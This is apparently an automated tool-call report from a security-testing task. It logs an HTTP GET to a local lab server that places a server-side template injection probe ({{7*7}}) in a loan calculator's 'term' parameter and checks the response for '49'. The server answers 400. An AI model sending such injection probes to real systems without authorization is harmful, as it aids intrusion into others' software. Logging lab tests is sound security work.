# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: total_loan_payments_term_ssti_
- **Call ID**: 3EL9bDq5RYyJvQXXkjm03uqIgHH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: "49"
method: GET
query-params: principal=10000&payment=212.47&term={{7*7}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/total_loan_payments)
[info] request packet (314 bytes):
GET /total_loan_payments?principal=10000&payment=212.47&term=%7B%7B7%2A7%7D%7D HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 164ns, connect: 129.151µs, server: 1.67566ms, total: 2.107606ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 45)
[info] request packet [size:314] saved to /home/djx/yakit-projects/temp/http-request-1196369059.txt
[info] response packet [size:299] saved to /home/djx/yakit-projects/temp/http-response-2288647495.txt
[info] response packet (299 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Thu, 28 May 2026 05:44:11 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Missing principal, payment or term parameters
[info] searching keyword pattern: 49
``````````

## STDERR

(empty)
